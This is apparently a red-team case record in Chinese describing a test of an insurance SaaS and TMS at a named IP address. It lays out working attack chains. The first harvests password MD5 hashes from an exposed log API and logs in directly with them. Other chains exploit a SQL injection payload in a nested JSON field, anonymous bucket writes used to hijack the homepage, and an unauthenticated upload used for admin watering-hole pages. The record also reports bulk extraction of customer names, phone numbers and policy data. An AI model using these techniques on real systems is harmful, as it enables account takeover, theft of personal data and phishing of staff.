# 案例：121.41.80.41（优盾 SaaS + TMS）— 日志哈希直登链（脱敏）

> 2026-11 实测。目标为授权测试资产。口令哈希全串不落此文件，用 `md5(<...>)` 表示。

## 资产形态

- 主站 SaaS（JSP + Nginx 1.24）: `/api/*` 业务面，含 CRM 线索、理赔、续保、系统用户
- 内部登录口 `:8086/inner_api/user/login`（非标准端口，主站扫描扫不到）
- 同 IP 另一套 TMS（`:8201`）: `/files/upload` 未授权、任意扩展名

## 链 A：日志哈希直登 → 扇出 → 三表落地

### A1 日志泄露

```
POST /api/sys/log/list
{"page":{"page":1,"pageSize":20}}
→ 104,079 条操作日志；每条 params 内嵌登录请求体，含 password 的 md5
```

### A2 三对齐

1. 日志里出现 `md5(<默认口令>)` —— 多个账号同值 ⇒ 默认口令确认；
2. 拿 `admin` / `test` 两个账号做对照：日志值与 `md5(已知明文)` 一致；
3. 抓登录请求：`password` 字段提交的正是这一串 hex ⇒ **登录字段接受哈希原串**。

### A3 直登

```
POST :8086/inner_api/user/login
{"username":"<user>","password":"<日志里的 hash>","openId":"oPB0001"}
→ 200；openId 只是必填、不绑定账号
```

无验证码、无失败锁定，实测 26–63 次/秒。

200 页 ≈ 4,000 条抽样 → 17 组 `(user, hash)` → **5 个账号直登成功**，其中 `xiangfei` 的口令从未被破解（纯靠日志哈希进入）。

失败两例：`yujie` / `xukun` —— 口令已改，属正常失败，不算判负。

### A4 扇出

用员工会话读业务表：

| 接口 | 规模 | 内容 |
|---|---|---|
| `/api/crm/leads` | 318 条 | 姓名 + 手机号 |
| `/api/claim/claim/page` | 1,732 条 | 报案 / 核定 / 赔付金额 |
| `/api/renewal/page` | 7,224 条 | 保单号 + 保额 |
| `/api/sys/user/list` | 313 条 | 用户花名册 |

再用「花名册 313 × 90 候选」补获 12 个哈希直登账号。

### A5 永久持有

`reset-password`（重置为已知值）→ 已验证账号永久持有。

## 链 A 的注入侧（同一目标，独立面）

```
POST /api/claim/claim/page
{"page":{"page":1,"pageSize":5},"entity":{"claimNo":"PBX' AND 2108=(SELECT (CASE WHEN ... END))-- -"}}
→ sqlmap: boolean-based blind / MySQL >= 5.0.0 / JSP + Django + Nginx
→ --privileges: FILE · SUPER · EXECUTE · SHUTDOWN 全在 ⇒ MySQL 侧 root
```

JSON 嵌套字段注入：`entity.claimNo` 落在 WHERE 子句，`page` 分页结构是固定包装 → 载荷要放进 **entity 的叶子字段**，不是顶层。

## 链 B：OSS 匿名写 + 品牌位 → 官网内容劫持

```
B1 OSS 桶匿名 PUT（任意扩展名/Content-Type）       200
B2 同桶匿名 ListBucket                              30,000 对象可枚举
B3 桶经 file.<主域> 对外服务，按给定 Content-Type 回吐
B4 首页「品牌位」23 条 imgUrl 全部指向该桶
B5 TMS /files/upload 未授权、任意扩展名（.html/.svg/.jsp 均收）
```

组合价值：B1+B4 = 官网首页可替换（内容劫持）；B5 = 诱饵页托管在**企业自有域**，邮件网关判为可信域。

## 链 C：平台会话 + 未授权上传 + 可信域 → 管理员水坑

控制端 `/files/upload` 无鉴权，落地文件按 uuid 命名、公网可读；上传 `.html`/`.svg` → 以 `text/html` / `image/svg+xml` 回吐 → 对管理员投递水坑页。

## 链 E（已证否，写清楚避免误报）

Werkzeug 调试台：`/console` 存在但 `PIN` 不可得；debug 模式未开。⇒ 本目标 RCE 面判负，不要再写「可能 RCE」。

## 复现要点

- 日志接口分页拉全量，`pageSize` 上限实测 200；
- 凭据表去重按 username（同一用户多次登录哈希相同）；
- 直登成功后先测权限，再决定打哪张表；
- 全程只读，`reset-password` 只在拿到授权后动（本案例未实际改密，只验证了可达性）。
